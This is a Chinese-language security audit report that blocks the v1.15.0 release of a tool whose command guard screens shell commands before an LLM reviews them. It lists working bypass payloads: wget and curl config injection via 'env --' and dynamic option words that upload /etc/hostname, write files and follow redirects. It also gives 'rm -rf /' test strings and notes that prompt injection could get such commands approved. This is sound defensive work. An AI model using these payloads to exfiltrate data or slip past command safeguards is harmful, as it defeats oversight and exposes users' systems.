# APIS v1.15.0 Round 4 独立终审复核与最终发版签发报告

## 1. 执行摘要与最终发版签发裁决

| 项目 | 内容 |
| --- | --- |
| 审计对象 | APIS v1.15.0 Round 3 修复提交及其回归测试 |
| 代码基线 | `d2aa9ac..HEAD`，`HEAD = 367d32e`（`fix(security): remediate v1.15.0 R3 audit findings (R3-01, R3-02)`） |
| 审计日期 | 2026-12-30（Asia/Shanghai） |
| 审计角色 | 外部独立零信任红队安全审计师（Round 4 极轻量终审复核与发版签发） |
| 审计范围 | `R3-01`、`R3-02`、`R2-05`、`H-02`、`H-03`、`H-04` 终态；`layer0.go`、`l3.go`、R3 回归测试；独立探针、真实 GNU 工具行为与指定门禁 |
| 工具基线 | Go 1.27.5（windows/amd64）；GNU bash 5.3.20；GNU Wget 1.25.0（WSL）；curl 8.24.0（OpenSSL/4.1.1，WSL）；Git 2.56.1 |
| 审计工作树 | 独立探针与临时脚本均已删除；在干净工作区执行全部门禁，最终仅新增本报告 |
| **最终发版签发裁决** | **BLOCK — 阻断发版** |

> **签发结论：BLOCK。**
>
> Round 3 原列的全部 5 组 `wget` PoC、指定变体、环境变量包装形式、正向对照，以及 `R3-02` 的全部要求路径均已按预期修复，且全部指定门禁通过。**但是，R3-01 的配置覆盖根因尚未完全封堵**：独立探针发现并经真实 GNU `env`/`wget`/`curl` 验证，`env -- NAME=VALUE` 与 `wget`/`curl` 的纯动态选项词仍可绕过 Layer 0，进入 `LLMReviewEligible=true` 的灰区，并实际完成 `/etc/hostname` 外传、配置文件写盘或重定向跟随（见 **R4-01**，High）。
>
> 因此 `R3-01` 为 **PARTIALLY CLOSED**，连带 `R2-05`、`H-02`、`H-03`、`H-04` 亦仍为 **PARTIALLY CLOSED**；`R3-02` 为 **CLOSED**。存在真实可复现的 High 级 Layer 0 绕过，当前不具备最终发版签发条件。

### 1.1 核销统计

- 本轮指定复核项：**1 项 CLOSED、5 项 PARTIALLY CLOSED、0 项 OPEN**。
  - CLOSED：`R3-02`。
  - PARTIALLY CLOSED：`R3-01`、`R2-05`、`H-02`、`H-03`、`H-04`。
- 本轮新增发现：**R4-01（High）**。
- 用户列明的 R3-01/R3-02 指定载荷与正向对照：**全部通过**；但自动化回归与本轮指定载荷未覆盖 R4-01 的两类同源入口。

---

## 2. 终态核销矩阵

| 编号 | 终态 | 关键源码/测试证据 | 独立复核结论 |
| --- | --- | --- | --- |
| **R3-01** | **PARTIALLY CLOSED** | `internal/server/guard/layer0.go:3151-3163,3165-3328`（wget `-e`/`--execute`/`--config` 与短参簇硬拦截）；`:2906-3148`（curl `-K`/`--config`）；`:177-186,350-364,410-426,759-902`（配置环境变量赋值与 env/sudo 包装）；`internal/server/guard/security_r3_audit_test.go:19-269` | 原 5 组 PoC、全部列明变体和正向对照在双档全部符合预期，均为 `EXFIL_FLAG_BLOCK` 硬拦截或安全灰区；但 `env --` 后置赋值及纯动态选项词仍可绕过，详见 R4-01。 |
| **R3-02** | **CLOSED** | `internal/guard/l3/l3.go:2349-2448,2568-2605`（动态选项不再提前终止扫描、`eval` 动态前缀尾部补扫）；`internal/guard/l3/security_r3_audit_test.go:16-148`；`internal/server/guard/security_r3_audit_test.go:281-335` | 5 组指定 L3 路径及 3 组负向对照均准确；命令在双档均判定 L3 且 `LLMReviewEligible=false`，控制组未被误提级。 |
| **R2-05** | **PARTIALLY CLOSED** | R2 的 `curl -L`/wget 默认重定向硬拦截仍有效；但 `wget` 动态 `-e` / `--execute` 仍可注入 `max_redirect=5` 并真实跟随 302（R4-01） | 原列重定向载荷已关闭，配置覆盖入口仍有残余。 |
| **H-02** | **PARTIALLY CLOSED** | 敏感写目标解析及既有规则仍有效；但 `env -- WGETRC=...`、动态 `wget --config=...` 仍可载入 `output_document` 配置（R4-01） | 既有写目标覆盖已修复，RC 配置覆盖入口未完全封堵。 |
| **H-03** | **PARTIALLY CLOSED** | 既有外传规则仍有效；但 `env -- WGETRC=...`、动态 `-e` / `--execute=` 仍可注入 `post_file` 并真实上传 `/etc/hostname`（R4-01） | 既有外传路径已关闭，同源配置注入入口仍有残余。 |
| **H-04** | **PARTIALLY CLOSED** | 既有云元数据重定向硬拦截仍有效；但动态 `-e` / `--execute=max_redirect=5` 仍可真实跟随 302（R4-01） | 既有重定向规则已关闭，动态配置覆盖仍可重开。 |

### 2.1 R3-01 指定项复核结果

独立探针通过 `Engine.EvaluateForAutoMode` 在 `smart_readonly` 与 `smart_ops` 双档下评估以下命令，结果一致：

| 复核类别 | 覆盖内容 | 结果 |
| --- | --- | --- |
| 原 R3 全部 5 组 PoC | `-e post_file=/etc/hostname`、`-e output_document=/tmp/...`、`-e max_redirect=5`、`--execute=max_redirect=5`、`WGETRC=/tmp/zz_wgetrc wget ...` | 全部 `L2, Layer0HardBlocked=true, LLMReviewEligible=false, EXFIL_FLAG_BLOCK` |
| 紧贴与短参簇 | `-emax_redirect=5`、`-qe max_redirect=5 -O-` | 全部硬拦截 |
| 3 字符起前缀 | `--exe=max_redirect=5`、`--config=/tmp/rc`、`--con=/tmp/rc` | 全部硬拦截 |
| 覆盖顺序 | `wget -e max_redirect=5 --max-redirect=0 ...` 与 `wget --max-redirect=0 -e max_redirect=5 ...` | 双向均硬拦截 |
| curl 配置入口 | `curl -K /tmp/rc ...`、`curl --config=/tmp/rc ...` | 全部硬拦截 |
| 环境变量注入 | `WGETRC`、`SYSTEM_WGETRC`、`CURL_HOME`、`HOME`、`XDG_CONFIG_HOME` 的行内赋值、分号链式、`export`/`declare`/`typeset`、`env`、`sudo`、`sudo env` 包装（5×8 组） | 全部硬拦截 |
| 正向对照 | `wget --max-redirect=0 -qO- https://127.0.0.1:8080/health`、`wget --max-redirect=0 --no-config -qO- ...`、`curl --connect-timeout 3 -sS https://127.0.0.1:8080/health` | 全部保持 `L2, Layer0HardBlocked=false, LLMReviewEligible=true`，未误杀 |

> 上述“R3-01 指定项”已通过，但“同源绕过”未通过：R4-01 证明配置注入根因仍存在。故 R3-01 不能标记为 CLOSED。

### 2.2 R3-02 同类路径复核结果

- `OPTS=-x; bash "$OPTS" -c 'rm -rf /'`：双档均为 `L3, Layer0HardBlocked=true, LLMReviewEligible=false, rule=L3_RM_PROTECTED_PATH`。
- `bash "$OPTS" -lc 'rm -rf /'`、`bash -o "$OPT" -c 'rm -rf /'`、`bash "-c$OPT" 'rm -rf /'`、`eval "$PREFIX" 'rm -rf /'`：均准确提级为 L3。
- `bash deploy.sh -c 'rm -rf /'` 与 `bash -- -c 'rm -rf /'`：保持 L2 NoAuto，未被误提级为 L3。
- `eval echo 'rm -rf /'`：保持 L2 且未判定 L3。

### 2.3 连带历史项结论

`R2-05`、`H-02`、`H-03`、`H-04` 的既有修复本身均保持有效，但共同依赖的 wget/curl 配置覆盖入口仍存在 R4-01 所述绕过，因此四项均维持 **PARTIALLY CLOSED**，不能随 R3-01 转为 CLOSED。

---

## 3. 新增发现清单

### R4-01（High）— `env --` 与纯动态选项词继续绕过 wget/curl 配置注入的 Layer 0 硬拦截

#### 位置与成因

- **入口 A：`env --` 后置环境变量赋值。** `internal/server/guard/layer0.go:759-819` 的 `checkLayer0PreUnwrap` 在遇到 `--` 时于 `:762-764` 直接跳出 env 扫描循环，未继续检查 `--` 之后的 `NAME=VALUE`；随后 `internal/guard/l3/ast.go:1066-1069,1216-1219` 在解包 `env` 时把 `--` 及其后的赋值消费并从最终命令中剔除。结果是对 wget/curl 真正生效的 `WGETRC`/`SYSTEM_WGETRC`/`CURL_HOME`/`HOME`/`XDG_CONFIG_HOME` 注入不再出现在任何 Layer 0 检查中。
- **入口 B：纯动态选项词。** `internal/server/guard/layer0.go:3177-3205` 的 wget 检查仅对 `StaticPrefix` 以 `--` 开头的动态词做危险长选项识别；形如 `"$E"` 的纯动态词 `StaticPrefix=""`，会被跳过。`:2928-3138` 的 curl 检查也没有对纯动态选项词做 fail-closed。只要上游变量展开为 `-e`、`--execute=...`、`--config=...`、`-K` 等，Layer 0 就看不到危险选项。

#### 独立 Guard 探针（双档结果一致）

| 类别 | 命令示例 | Guard 结果 |
| --- | --- | --- |
| `env --` 配置注入 | `env -- WGETRC=/tmp/rc wget --max-redirect=0 -qO- http://127.0.0.1:18082/echo` | `L2, Layer0HardBlocked=false, LLMReviewEligible=true, NOT_IN_STATIC_ALLOWLIST` |
| `env --` 配置注入 | `env -- SYSTEM_WGETRC=/tmp/rc wget --max-redirect=0 -qO- ...` | 同上 |
| `env --` 配置注入 | `env -- CURL_HOME=/tmp curl -sS http://127.0.0.1:8080/health` | 同上 |
| `env --` 配置注入 | `env -- HOME=/tmp wget --max-redirect=0 -qO- ...`、`env -- XDG_CONFIG_HOME=/tmp curl -sS ...` | 同上 |
| 嵌套包装 | `sudo env -- WGETRC=/tmp/rc wget ...`、`command env -- WGETRC=/tmp/rc wget ...` | 同上 |
| 动态 wget 短选项 | `E=-e; wget --max-redirect=0 "$E" post_file=/etc/hostname -qO- ...` | `L2, Layer0HardBlocked=false, LLMReviewEligible=true, rule=L2_ENV_ASSIGNMENT` |
| 动态 wget 长选项 | `E='--execute=post_file=/etc/hostname'; wget --max-redirect=0 "$E" -qO- ...` | 同上 |
| 动态 wget 配置 | `R='--config=/tmp/rc'; wget --max-redirect=0 "$R" -qO- ...` | 同上 |
| 动态 curl 短选项 | `K=-K; curl "$K" /tmp/rc http://127.0.0.1:8080/health` | 同上 |
| 动态 curl 配置 | `C='--config=/tmp/rc'; curl "$C" http://127.0.0.1:8080/health` | 同上 |

#### 真实工具验证（WSL）

| 验证载荷 | 真实行为 |
| --- | --- |
| `env -- WGETRC=... wget --max-redirect=0 -qO- http://127.0.0.1:18765/echo`（wgetrc 含 `post_file = /etc/hostname`） | Wget 1.25.0 退出码 0，本地 HTTP 服务收到 11 字节 `/etc/hostname` 内容 |
| `env -- SYSTEM_WGETRC=... wget ...` | 同上，退出码 0，收到 11 字节 |
| `env -- CURL_HOME=... curl -sS ...`（`.curlrc` 含 `output = ...`） | curl 8.24.0 退出码 0，成功写出 18 字节响应体 |
| `E=-e; wget --max-redirect=0 "$E" post_file=/etc/hostname -qO- ...` | 退出码 0，收到 11 字节 `/etc/hostname` 内容 |
| `E='--execute=post_file=/etc/hostname'; wget ... "$E" ...` | 退出码 0，收到 11 字节 |
| `R='--config=...'; wget ... "$R" ...` | 退出码 0，收到 11 字节 |
| `K=-K; curl "$K" ...`、`C='--config=...'; curl "$C" ...` | 退出码 0，按注入配置成功写出 18 字节响应体 |
| `E=-e; wget --max-redirect=0 "$E" max_redirect=5 -qO- http://127.0.0.1:18766/redirect` | 退出码 0，真实跟随 302 并输出 `R4_REDIRECT_FOLLOWED` |
| `E='--execute=max_redirect=5'; wget --max-redirect=0 "$E" -qO- http://127.0.0.1:18766/redirect` | 退出码 0，真实跟随 302 并输出 `R4_REDIRECT_FOLLOWED` |

#### 影响

两档下 Layer 0 都未硬拦截，命令进入 `LLMReviewEligible=true` 灰区。`smart_ops` 下 LLM 误判或提示词注入可批准命令，实际造成本地敏感文件外传、按攻击者配置写盘、或经 302 访问云元数据；直接重开 `R3-01`、`R2-05`、`H-02`、`H-03`、`H-04`。这违反了“配置覆盖、外传、写盘和重定向风险在 Layer 0 永不进入 LLM”的契约。

#### 修复建议

1. `checkLayer0PreUnwrap` 遇到 env 的 `--` 时不得直接返回：继续扫描 `--` 之后直到命令名之前的 `NAME=VALUE`，并对配置注入变量 fail-closed；同时处理 `sudo env --`、`command env --` 等嵌套顺序。
2. 对 wget 与 curl 的任何 `HasParamExp || HasDynamic` 参数做 fail-closed Layer 0 硬拦截，除非能静态证明其完整值不可能是选项或危险值；至少对完全动态的选项词（包括 `"$E"`、`"$K"`）禁止进入 LLM 灰区。
3. 增补 R4 回归测试：`env --` × 5 个配置变量、嵌套 `sudo/command env --`、动态 `wget -e/--execute/--config`、动态 `curl -K/--config`，以及动态 `max_redirect` 的 302 行为验证。

> 除 R4-01 外，本轮未发现其他新增漏洞。

---

## 4. 门禁复跑结果

### 4.1 用户指定门禁（干净工作区）

| 门禁命令 | 结果 | 说明 |
| --- | --- | --- |
| `CGO_ENABLED=0 go build ./...` | **PASS** | exit 0，13.52s，无输出 |
| `CGO_ENABLED=0 go test -run=^$ ./...` | **PASS** | exit 0，15.04s，全部包测试编译通过 |
| `go test -race -count=1 ./internal/server/guard/... ./internal/guard/l3/...` | **PASS** | exit 0，14.34s；`internal/server/guard` 1.915s、`internal/guard/l3` 1.286s |
| `git grep -nE '"regexp"|regexp\.' -- internal/server/guard/ internal/guard/` | **PASS** | exit 1（零命中），无 `regexp` 包导入或调用 |
| `git grep -nE 'dangerouslySetInnerHTML[[:space:]]*[=:]' -- web/src/` | **PASS** | exit 1（零命中） |

### 4.2 变更边界与红线核查

`git diff --stat d2aa9ac..HEAD`：**5 files changed, 917 insertions(+), 74 deletions(-)**。

| 变更文件 | 状态 |
| --- | --- |
| `docs/audits/release-v1.15.0/security-audit-v1.15.0-r3.md` | 新增（Round 3 报告） |
| `internal/server/guard/layer0.go` | 修改 |
| `internal/server/guard/security_r3_audit_test.go` | 新增 |
| `internal/guard/l3/l3.go` | 修改 |
| `internal/guard/l3/security_r3_audit_test.go` | 新增 |

- 指定禁改范围 `orchestrator.go`、`internal/server/ai/`、`internal/server/api/`、`internal/server/store/`、`web/`、`internal/agent/relay/`、`internal/server/hub/` 的 diff 均为空。
- `internal/server/guard/` 与 `internal/guard/` 零 `regexp` 包导入/调用。
- `web/src/` 零 `dangerouslySetInnerHTML` 使用。

### 4.3 独立探针与清理

- 独立 Guard 探针共 **77 条命令 × 2 档 = 154 次评估**，覆盖指定原始载荷、全部列明变体、正向对照及 R4-01 同源绕过。
- 真实 GNU Wget 1.25.0 / curl 8.24.0 / bash 5.3.20 在 WSL 中完成上传、写盘与 302 重定向行为验证；本地测试服务、临时脚本和探针目录已全部清理。
- 全部门禁在 `git status --short` 为空时执行；最终仅新增本报告。

---

## 5. 最终签发表态

**BLOCK — 阻断发版。**

`R3-02` 已关闭，R3-01 的原列指定载荷与正向对照也已正确修复；但 R4-01 仍提供真实可执行、双档可进入 LLM 灰区的 High 级绕过（`env --` 环境配置注入与 wget/curl 纯动态选项词），并实际外传 `/etc/hostname`、写入本地文件及跟随 302。存在未关闭 High 与可复现的 Layer 0 契约破坏，v1.15.0 不应签发；修复 R4-01、补齐回归测试并重新终审后再行签发。
